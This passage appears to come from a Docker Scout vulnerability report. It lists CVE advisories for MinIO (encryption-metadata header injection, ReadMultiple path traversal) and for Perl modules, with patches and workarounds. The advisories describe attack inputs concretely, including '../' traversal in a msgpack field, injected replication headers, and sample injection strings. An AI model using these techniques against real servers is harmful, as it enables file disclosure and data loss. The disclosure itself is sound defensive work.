- [MinIO AIStor](https://min.io/aistor)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-34204?s=github&n=minio&ns=github.com%2Fminio&t=golang&vr=%3E%3D0.0.0-20240328174456-468a9fae83e9%2C%3C%3D0.0.0-20260212201848-7aac2a2c5b7c"><img alt="high 7.1: CVE--2026--34204" src="https://img.shields.io/badge/CVE--2026--34204-lightgrey?label=high%207.1&labelColor=e25d68"/></a> <i>Improper Authentication</i>

<table>
<tr><td>Affected range</td><td><code>>=0.0.0-20240328174456-468a9fae83e9<br/><=0.0.0-20260212201848-7aac2a2c5b7c</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>CVSS Score</td><td><code>7.1</code></td></tr>
<tr><td>CVSS Vector</td><td><code>CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:N/VI:L/VA:H/SC:N/SI:N/SA:N</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.143%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>3rd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

## Impact

_What kind of vulnerability is it? Who is impacted?_

A flaw in `extractMetadataFromMime()` allows any authenticated user with `s3:PutObject` permission to inject internal server-side encryption metadata into objects by sending crafted `X-Minio-Replication-*` headers on a normal PutObject request. The server unconditionally maps these headers to `X-Minio-Internal-*` encryption metadata without verifying that the request is a legitimate replication request. Objects written this way carry bogus encryption keys and become **permanently unreadable** through the S3 API.

Any authenticated user or service with `s3:PutObject` permission on any bucket can make objects permanently unreadable by injecting fake SSE encryption metadata. The attacker sends a standard PutObject request with `X-Minio-Replication-Server-Side-Encryption-*` headers but **without** the `X-Minio-Source-Replication-Request` header that marks legitimate replication traffic. The server maps these headers to internal encryption metadata (`X-Minio-Internal-Server-Side-Encryption-Sealed-Key`, etc.), causing all subsequent GetObject and HeadObject calls to treat the object as encrypted with keys that do not exist.

This is a targeted denial-of-service vulnerability. An attacker can selectively corrupt individual objects or entire buckets. The `ReplicateObjectAction` IAM permission is never checked because the request is a normal PutObject, not a replication request.

**Affected component:** `cmd/handler-utils.go`, function `extractMetadataFromMime()`.

## Affected Versions

All MinIO releases through the final release of the minio/minio open-source project.

The vulnerability was introduced in commit `468a9fae83e965ecefa1c1fdc2fc57b84ece95b0` ("Enable replication of SSE-C objects", [PR #19107](https://github.com/minio/minio/pull/19107), 2024-03-28). The first affected release is `RELEASE.2024-03-30T09-41-56Z`.

## Patches

**Fixed in**: MinIO AIStor RELEASE.2026-03-26T21-24-40Z

### Binary Downloads

| Platform | Architecture | Download |
| -------- | ------------ | -------- |
| Linux | amd64 | [minio](https://dl.min.io/aistor/minio/release/linux-amd64/minio) |
| Linux | arm64 | [minio](https://dl.min.io/aistor/minio/release/linux-arm64/minio) |
| macOS | arm64 | [minio](https://dl.min.io/aistor/minio/release/darwin-arm64/minio) |
| macOS | amd64 | [minio](https://dl.min.io/aistor/minio/release/darwin-amd64/minio) |
| Windows | amd64 | [minio.exe](https://dl.min.io/aistor/minio/release/windows-amd64/minio.exe) |

### FIPS Binaries

| Platform | Architecture | Download |
| -------- | ------------ | -------- |
| Linux | amd64 | [minio.fips](https://dl.min.io/aistor/minio/release/linux-amd64/minio.fips) |
| Linux | arm64 | [minio.fips](https://dl.min.io/aistor/minio/release/linux-arm64/minio.fips) |

### Package Downloads

| Format | Architecture | Download |
| ------ | ------------ | -------- |
| DEB | amd64 | [minio_20260326212440.0.0_amd64.deb](https://dl.min.io/aistor/minio/release/linux-amd64/minio_20260326212440.0.0_amd64.deb) |
| DEB | arm64 | [minio_20260326212440.0.0_arm64.deb](https://dl.min.io/aistor/minio/release/linux-arm64/minio_20260326212440.0.0_arm64.deb) |
| RPM | amd64 | [minio-20260326212440.0.0-1.x86_64.rpm](https://dl.min.io/aistor/minio/release/linux-amd64/minio-20260326212440.0.0-1.x86_64.rpm) |
| RPM | arm64 | [minio-20260326212440.0.0-1.aarch64.rpm](https://dl.min.io/aistor/minio/release/linux-arm64/minio-20260326212440.0.0-1.aarch64.rpm) |

### Container Images

```bash
# Standard
docker pull quay.io/minio/aistor/minio:RELEASE.2026-03-26T21-24-40Z
podman pull quay.io/minio/aistor/minio:RELEASE.2026-03-26T21-24-40Z

# FIPS
docker pull quay.io/minio/aistor/minio:RELEASE.2026-03-26T21-24-40Z.fips
podman pull quay.io/minio/aistor/minio:RELEASE.2026-03-26T21-24-40Z.fips
```

### Homebrew (macOS)

```bash
brew install minio/aistor/minio
```

## Workarounds

[Users of the open-source `minio/minio` project should upgrade to MinIO AIStor `RELEASE.2026-03-26T21-24-40Z` or later.](https://docs.min.io/enterprise/aistor-object-store/upgrade-aistor-server/community-edition/)

If upgrading is not immediately possible:

- **Restrict replication headers at a reverse proxy / load balancer.** Drop or reject any request containing `X-Minio-Replication-Server-Side-Encryption-*` headers that does not also carry `X-Minio-Source-Replication-Request`. This blocks the injection path without modifying the server.

- **Audit IAM policies.** Limit `s3:PutObject` grants to trusted principals. While this reduces the attack surface, it does not eliminate the vulnerability since any authorized user can exploit it.

## References

- Introducing commit: [`468a9fae8`](https://github.com/minio/minio/commit/468a9fae83e965ecefa1c1fdc2fc57b84ece95b0) ([PR #19107](https://github.com/minio/minio/pull/19107))
- [MinIO AIStor](https://min.io/aistor)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-42600?s=github&n=minio&ns=github.com%2Fminio&t=golang&vr=%3E%3D0.0.0-20220724015452%2C%3C0.0.0-20260414213245"><img alt="medium 6.9: CVE--2026--42600" src="https://img.shields.io/badge/CVE--2026--42600-lightgrey?label=medium%206.9&labelColor=fbb552"/></a> <i>Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')</i>

<table>
<tr><td>Affected range</td><td><code>>=0.0.0-20220724015452<br/><0.0.0-20260414213245</code></td></tr>
<tr><td>Fixed version</td><td><code>0.0.0-20260414213245</code></td></tr>
<tr><td>CVSS Score</td><td><code>6.9</code></td></tr>
<tr><td>CVSS Vector</td><td><code>CVSS:4.0/AV:N/AC:L/AT:N/PR:H/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N</code></td></tr>
<tr><td>EPSS Score</td><td><code>9.219%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>96th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

### Impact

_What kind of vulnerability is it? Who is impacted?_

A path traversal vulnerability in MinIO's `ReadMultiple` internode storage-REST
endpoint allows a caller holding the cluster root JWT to read files from
outside the configured drive roots, bounded only by the MinIO process UID.

Distributed-erasure (multi-node) MinIO deployments are impacted. Single-node
standalone deployments do not register the route and are not affected. The
attack requires an HS512 JWT signed with `MINIO_ROOT_PASSWORD` and carrying
`accessKey = MINIO_ROOT_USER` — the same secret every peer in the cluster
holds to authenticate internode traffic, so a compromised peer or any actor in
possession of the root credential can mint one.

The `ReadMultiple` handler (`cmd/storage-rest-server.go`) decodes a msgpack
`ReadMultipleReq` body containing `Bucket`, `Prefix`, and `Files` fields and
forwards them to `xlStorage.ReadMultiple` (`cmd/xl-storage.go`) without
validation:

```go
volumeDir := pathJoin(s.drivePath, req.Bucket)          // traversal resolves here
for _, f := range req.Files {
    fullPath := pathJoin(volumeDir, req.Prefix, f)
    data, mt, err = s.readAllDataWithDMTime(ctx, req.Bucket, volumeDir, fullPath)
}
```

`pathJoin` calls `path.Clean`, which resolves `..` components and produces an
absolute path anywhere on the filesystem — it is not a root jail. The global
`setRequestValidityMiddleware` rejects `..` in `r.URL.Path` and `r.Form` but
does not inspect request bodies, so msgpack-encoded traversal bypasses it.
Sibling storage methods (`StatInfoFile`, `ReadFileHandler`, `ReadVersion`)
validate their volume argument through `s.getVolDir(volume)`, which rejects
`..`; `ReadMultiple` skips this call.

The attacker sends `POST /minio/storage/{drivePath}/v63/rmpl` with a
msgpack-encoded body carrying `../` sequences in the `Bucket` field. The
server opens the resulting path via `os.OpenFile` with `O_RDONLY|O_NOATIME`
and returns its contents in the msgpack response stream.

**Impact by deployment:**

- **Bare-metal with `User=minio` in the systemd unit** — the `O_NOATIME`
  ownership check bounds the read to files owned by the MinIO UID. Reachable
  secrets include TLS private keys, KMS/KES key material, systemd credentials,
  and data belonging to other tenants sharing the same UID on the host.
  Secrets leaked this way persist across cluster credential rotation.

- **Containerized running as UID 0** (the historical default for the official
  Docker image, `docker-compose` examples, and Helm charts without
  `securityContext.runAsNonRoot`) — the primitive escalates to arbitrary
  host-filesystem disclosure: `/etc/shadow`, `/root/**`, Kubernetes
  service-account tokens, cloud-init metadata caches.

**Affected components:** `cmd/storage-rest-server.go` (`ReadMultiple` handler),
`cmd/xl-storage.go` (`xlStorage.ReadMultiple`).

**CWE:** CWE-22 (Improper Limitation of a Pathname to a Restricted Directory
— 'Path Traversal')

**CVSS v4.0 Score:** 6.9 (Medium)

**Vector:** `CVSS:4.0/AV:N/AC:L/AT:N/PR:H/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N`

### Affected Versions

All MinIO releases from `RELEASE.2022-07-24T01-54-52Z` through the final
release of the minio/minio open-source project, `RELEASE.2025-09-07T16-13-09Z`.

The vulnerability was introduced in commit
[`f939d1c18`](https://github.com/minio/minio/commit/f939d1c1831c71f4b1c14df6d9cd62b12ccce7a3)
("Independent Multipart Uploads",
[PR #15346](https://github.com/minio/minio/pull/15346)), which added the
`ReadMultiple` storage-REST endpoint as part of the multipart upload
redesign. The first affected release is `RELEASE.2022-07-24T01-54-52Z`.

### Patches

**Fixed in**: MinIO AIStor `RELEASE.2026-04-14T21-32-45Z` (recommended
upgrade target). The fix — which removed the `ReadMultiple` handler, the
corresponding storage-driver method, the msgpack datatypes, the REST-client
wrapper, and the route registration — first shipped in **MinIO AIStor
`RELEASE.2024-10-23T19-38-07Z`**. Every AIStor release from
`RELEASE.2024-10-23T19-38-07Z` onward is unaffected; users should upgrade to
`RELEASE.2026-04-14T21-32-45Z` or later to pick up the accumulated fixes and
improvements shipped since.

#### Binary Downloads

| Platform | Architecture | Download                                                                    |
| -------- | ------------ | --------------------------------------------------------------------------- |
| Linux    | amd64        | [minio](https://dl.min.io/aistor/minio/release/linux-amd64/minio)           |
| Linux    | arm64        | [minio](https://dl.min.io/aistor/minio/release/linux-arm64/minio)           |
| macOS    | arm64        | [minio](https://dl.min.io/aistor/minio/release/darwin-arm64/minio)          |
| macOS    | amd64        | [minio](https://dl.min.io/aistor/minio/release/darwin-amd64/minio)          |
| Windows  | amd64        | [minio.exe](https://dl.min.io/aistor/minio/release/windows-amd64/minio.exe) |

#### FIPS Binaries

| Platform | Architecture | Download                                                                    |
| -------- | ------------ | --------------------------------------------------------------------------- |
| Linux    | amd64        | [minio.fips](https://dl.min.io/aistor/minio/release/linux-amd64/minio.fips) |
| Linux    | arm64        | [minio.fips](https://dl.min.io/aistor/minio/release/linux-arm64/minio.fips) |

#### Package Downloads

| Format | Architecture | Download                                                                                                                            |
| ------ | ------------ | ----------------------------------------------------------------------------------------------------------------------------------- |
| DEB    | amd64        | [minio_20260414213245.0.0_amd64.deb](https://dl.min.io/aistor/minio/release/linux-amd64/minio_20260414213245.0.0_amd64.deb)         |
| DEB    | arm64        | [minio_20260414213245.0.0_arm64.deb](https://dl.min.io/aistor/minio/release/linux-arm64/minio_20260414213245.0.0_arm64.deb)         |
| RPM    | amd64        | [minio-20260414213245.0.0-1.x86_64.rpm](https://dl.min.io/aistor/minio/release/linux-amd64/minio-20260414213245.0.0-1.x86_64.rpm)   |
| RPM    | arm64        | [minio-20260414213245.0.0-1.aarch64.rpm](https://dl.min.io/aistor/minio/release/linux-arm64/minio-20260414213245.0.0-1.aarch64.rpm) |

#### Container Images

```bash
# Standard
docker pull quay.io/minio/aistor/minio:RELEASE.2026-04-14T21-32-45Z
podman pull quay.io/minio/aistor/minio:RELEASE.2026-04-14T21-32-45Z

# FIPS
docker pull quay.io/minio/aistor/minio:RELEASE.2026-04-14T21-32-45Z.fips
podman pull quay.io/minio/aistor/minio:RELEASE.2026-04-14T21-32-45Z.fips
```

#### Homebrew (macOS)

```bash
brew install minio/aistor/minio
```

### Workarounds

- [Users of the open-source `minio/minio` project should upgrade to MinIO AIStor `RELEASE.2026-04-14T21-32-45Z` or later.](https://docs.min.io/enterprise/aistor-object-store/upgrade-aistor-server/community-edition/)

If upgrading is not immediately possible:

- **Rotate the root credential and restrict who holds it.** The exploit
  requires a JWT signed with `MINIO_ROOT_PASSWORD`. Treat the root credential
  as the host-filesystem disclosure primitive that it is: rotate it after any
  suspected exposure, store it only in the secret manager that bootstraps the
  cluster, and do not hand it to applications or operators who only need
  object-level access.

- **Do not run the MinIO container as UID 0.** Set
  `securityContext.runAsNonRoot: true` (and a non-zero `runAsUser`) in
  Kubernetes manifests, or add `--user` to `docker run`. This reduces the
  blast radius from arbitrary host-filesystem disclosure to MinIO-UID-owned
  files only.

- **Restrict the internode storage-REST port at the network layer.** In
  distributed deployments, the storage-REST route is served on the same port
  as the S3 API by default. Where feasible, use `--internode-port` to expose
  internode traffic on a separate interface reachable only from other cluster
  peers, and block that interface from client networks.

### Credits

- **Finders:** Discovered by Claude, Anthropic's AI assistant, and triaged by
  **Adrian Denkiewicz** at **Doyensec** in collaboration with **Anthropic
  Research**.

### Resources

- Introducing commit: [`f939d1c18`](https://github.com/minio/minio/commit/f939d1c1831c71f4b1c14df6d9cd62b12ccce7a3)
  ([PR #15346](https://github.com/minio/minio/pull/15346))
- [CWE-22 — Improper Limitation of a Pathname to a Restricted Directory](https://cwe.mitre.org/data/definitions/22.html)
- [CVE-2022-35919 — MinIO admin-authenticated path traversal in server-update endpoint (same class, different channel)](https://github.com/minio/minio/security/advisories/GHSA-gr9v-6pcm-rqvg)
- [MinIO AIStor](https://min.io/aistor)

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 2" src="https://img.shields.io/badge/C-2-8b1924"/> <img alt="high: 1" src="https://img.shields.io/badge/H-1-e25d68"/> <img alt="medium: 4" src="https://img.shields.io/badge/M-4-fbb552"/> <img alt="low: 1" src="https://img.shields.io/badge/L-1-fce1a9"/> <img alt="unspecified: 14" src="https://img.shields.io/badge/U-14-lightgrey"/><strong>perl-base</strong> <code>5.40.1-6+deb13u1</code> (deb)</summary>

<small><code>pkg:deb/debian/perl-base@5.40.1-6%2Bdeb13u1?arch=amd64&distro=debian-13.8&upstream=perl</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-151128?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="critical : CVE--2026--151128" src="https://img.shields.io/badge/CVE--2026--151128-lightgrey?label=critical%20&labelColor=8b1924"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.746%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>57th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Module::Load versions before 0.40 for Perl allow code injection through the package, module and import names passed to load_remote and autoload_remote.  Module::Load loads modules and files at runtime.  Both functions build a Perl statement from these values and run it with a string eval. Nothing checks them, so a semicolon in the package name, a single quote in the module name or a slash in an import name ends the surrounding syntax, and the rest of the value runs as code.  An attacker who can choose any of these values can run arbitrary Perl code in the process.

---
- perl 5.44.0-4 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157740)
https://lists.security.metacpan.org/cve-announce/msg/45820383/
https://github.com/jib/module-load/commit/bbffd45e84e217201414ddf382af1766fdff2684 (0.40)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-151129?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="critical : CVE--2026--151129" src="https://img.shields.io/badge/CVE--2026--151129-lightgrey?label=critical%20&labelColor=8b1924"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.816%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>59th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Module::Load versions from 0.22 before 0.40 for Perl allow files outside of @<!-- -->INC to be loaded via module names with repeated leading separators.  Module::Load loads modules and files at runtime.  This is an incomplete fix of CVE-2011-10043. Version 0.22 removes a single leading empty element when it splits a module name into path components. A name with two or more leading separators, such as "::::tmp::x" or "''tmp'x", keeps an empty first element, so it becomes the absolute path /tmp/x.pm and is loaded without searching @<!-- -->INC. These names contain only word characters and separators, so load treats them as module names and a check such as /^[\w:]+$/ accepts them.  An attacker who can choose a module name passed to load or autoload, and can place a file at a path made of word characters, can run that file as Perl code.

---
- perl 5.44.0-4 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157740)
https://lists.security.metacpan.org/cve-announce/msg/45820385/
https://github.com/jib/module-load/commit/3caca1b990e6222f7c3f0ec64474d1e89bec7c1c (0.40)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-148636?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--148636" src="https://img.shields.io/badge/CVE--2026--148636-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>1.101%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>68th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

CPAN::Meta::YAML versions before 0.021 for Perl take quadratic time to load a value containing a long run of whitespace.  CPAN::Meta::YAML reads and writes a subset of YAML for CPAN Meta files.  Trailing whitespace is stripped from each scalar value with s/\s*\z//. Because \s* can match the empty string, the match is attempted at every offset, and inside a run of whitespace followed by another character each attempt scans the rest of the run before failing. The time grows with the square of the run's length.  An attacker who can supply a YAML document can exhaust CPU with a single long line.

---
- libcpan-meta-yaml-perl 0.021-1 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157031)
[trixie] - libcpan-meta-yaml-perl <no-dsa> (Minor issue)
[bookworm] - libcpan-meta-yaml-perl <postponed> (Minor issue)
- perl 5.44.0-4 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157032)
https://lists.security.metacpan.org/cve-announce/msg/45730513/

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-139842?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--139842" src="https://img.shields.io/badge/CVE--2026--139842-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.227%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>14th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

File::Path versions before 2.21 for Perl allow CPU and memory exhaustion via a long path of many components in make_path.  File::Path creates and removes directory trees.  For a missing directory, make_path and mkpath recurse on the parent before calling mkdir, and every level holds its own copy of the path. A path longer than the system allows fails every lookup, so the recursion runs once per component before the first mkdir fails. CPU time and memory grow with the square of the path length.  An attacker who can supply a path to make_path can exhaust CPU and memory with a single long path.

---
- perl 5.44.0-4 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157655)
https://lists.security.metacpan.org/cve-announce/msg/45827983/
https://github.com/jkeenan/File-Path/commit/a9e666e9cd563a8442622f6642f6900ffbecf000 (2.21)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-139845?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--139845" src="https://img.shields.io/badge/CVE--2026--139845-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.156%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>5th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

File::Path versions from 2.12_008 before 2.21 for Perl block indefinitely in remove_tree when a directory is replaced with a symlink to a FIFO.  File::Path creates and removes directory trees.  When remove_tree or rmtree cannot chdir into an entry that lstat reported as a directory, they open it by name to change its permissions, and compare the handle with the lstat result only afterwards. The open follows symlinks and blocks. If the entry was replaced with a symlink to a FIFO after the lstat, the chdir fails and the open waits for a writer.  A local user who can rename entries in a tree that another process removes can hang that process.

---
- perl 5.44.0-4 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157655)
https://lists.security.metacpan.org/cve-announce/msg/45827976/
https://github.com/jkeenan/File-Path/commit/1cd7cbf8123054d6d360e2a7846a2b5d7a75b5f5 (2.21)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-139843?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--139843" src="https://img.shields.io/badge/CVE--2026--139843-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.193%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>9th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

File::Path versions before 2.21 for Perl allow memory exhaustion via a deeply nested directory tree in remove_tree.  File::Path creates and removes directory trees.  At every directory level, remove_tree and rmtree keep the path from the top of the tree to the current entry, once for messages and once as the prefix passed to the next level. The walk uses chdir, so the system's path length limit does not bound the depth, and memory grows with the square of the depth.  A local user who can create directories in a tree that another process removes can exhaust that process's memory.

---
- perl 5.44.0-4 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157655)
https://lists.security.metacpan.org/cve-announce/msg/45827981/
https://github.com/jkeenan/File-Path/commit/ead90237bde0d4fe842b3f9e7ebaaab7a4444421 (2.21)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-139841?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--139841" src="https://img.shields.io/badge/CVE--2026--139841-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.154%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>4th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

File::Path versions before 2.21 for Perl change the mode or owner of arbitrary files when a directory just created by make_path is replaced with a symlink.  File::Path creates and removes directory trees.  When given the chmod, owner or group options, make_path and mkpath create each directory and then apply chown and chmod to its pathname, with no check that it still names that directory.  A local user who can write to the parent directory can swap in a symlink between the two steps, so a privileged caller changes the mode or owner of the symlink's target.

---
- perl 5.44.0-4 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157655)
https://lists.security.metacpan.org/cve-announce/msg/45827979/
https://github.com/jkeenan/File-Path/commit/8c962f3b6c8f977c5909c5a27081723192f016ad (2.21)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2011-4116?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2011--4116" src="https://img.shields.io/badge/CVE--2011--4116-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.524%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>46th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

_is_safe in the File::Temp module for Perl does not properly handle symlinks.

---
- perl <unfixed> (unimportant; bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=776268)
http://thread.gmane.org/gmane.comp.security.oss.general/6174/focus=6177
https://github.com/Perl-Toolchain-Gang/File-Temp/issues/14

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-93469?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--93469" src="https://img.shields.io/badge/CVE--2026--93469-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Net::Cmd versions before 3.16 for Perl buffer server responses of any size in memory.  getline collects data until a line ending arrives, response keeps every line of a multiline reply, and read_until_dot keeps every line up to the terminating dot when called without a filehandle. None of them has a size limit. The timeout only measures inactivity, so it does not stop a server that keeps sending.  A malicious server can exhaust the memory of a client built on Net::Cmd, such as Net::SMTP, Net::FTP, Net::POP3 or Net::NNTP.

---
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159926)
https://lists.security.metacpan.org/cve-announce/msg/46119685/
https://github.com/steve-m-hay/perl-libnet/commit/3b6f054bfee28c62983e0069eb32f7775ab7df19 (v3.16)
https://github.com/steve-m-hay/perl-libnet/commit/a6caebda645065b2135fcb7e35f7e7f00489b0eb (v3.16)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-162488?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--162488" src="https://img.shields.io/badge/CVE--2026--162488-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Time::Local versions before 1.37 for Perl return a wrong epoch for a valid date after a call with an out-of-range or fractional year poisons the day count cache.  Time::Local computes epoch times from local and GMT time.  The number of days before each month is cached under a key that keeps only 16 bits of the month and year and drops any fraction, and the year is not range checked. A year such as 67560 or 2024.5 shares a key with 2024. If it is seen first, its day count is returned for that month of 2024 for the life of the process.  Example:    timegm( 0, 0, 0, 1, 0, 67560 );   timegm( 0, 0, 0, 1, 0, 2024 );  # 2069820432000, not 1704067200  An attacker who supplies the year of a date that an application converts can make later conversions of valid dates return a wrong epoch.

---
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159919)
https://lists.security.metacpan.org/cve-announce/msg/46119263/
https://github.com/houseabsolute/Time-Local/security/advisories/GHSA-988v-rv5m-68v8
https://github.com/houseabsolute/Time-Local/commit/d3f70bbc47c79ddb02ae77c483b9419cdb284134 (v1.37)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-161207?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--161207" src="https://img.shields.io/badge/CVE--2026--161207-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Net::Config versions from 1.0607 before 3.19 for Perl run the user's .libnetrc file as Perl code in a set-gid process.  When loaded, Net::Config runs .libnetrc from the home directory of the user. It skips the file if the real and effective user IDs differ, but does not compare the group IDs.  A local user can run arbitrary code with the group privileges of a set-gid Perl program that loads Net::Config, directly or through a module such as Net::FTP or Net::SMTP.

---
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159926)
https://lists.security.metacpan.org/cve-announce/msg/46119685/
https://github.com/steve-m-hay/perl-libnet/commit/886d11f7907a787af00d2b6b0fc2dfc2ff29467c (v3.19)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-160813?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--160813" src="https://img.shields.io/badge/CVE--2026--160813-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

JSON::PP versions from 3.99_01 before 4.19 for Perl allow JSON injection via unencoded FREEZE return values under allow_tags in encode.  With allow_tags, encode calls an object's FREEZE method and writes the returned values as the array of a tagged value. They are joined into the output as they are instead of being encoded as JSON, so a string such as `0],"role":["admin"` closes the array and adds a key to the enclosing object.  An attacker who controls a string returned by FREEZE can add or overwrite keys in the encoded JSON. If the output is decoded with allow_tags, they can also have THAW called with chosen arguments on any loaded class that defines it.

---
- libjson-pp-perl 4.19000-1
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159924)
https://lists.security.metacpan.org/cve-announce/msg/46118895/
https://github.com/makamaka/JSON-PP/commit/76ffa0b1f5237e57433ee05a0ff8576434b1bf2c (4.19)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-160812?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--160812" src="https://img.shields.io/badge/CVE--2026--160812-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

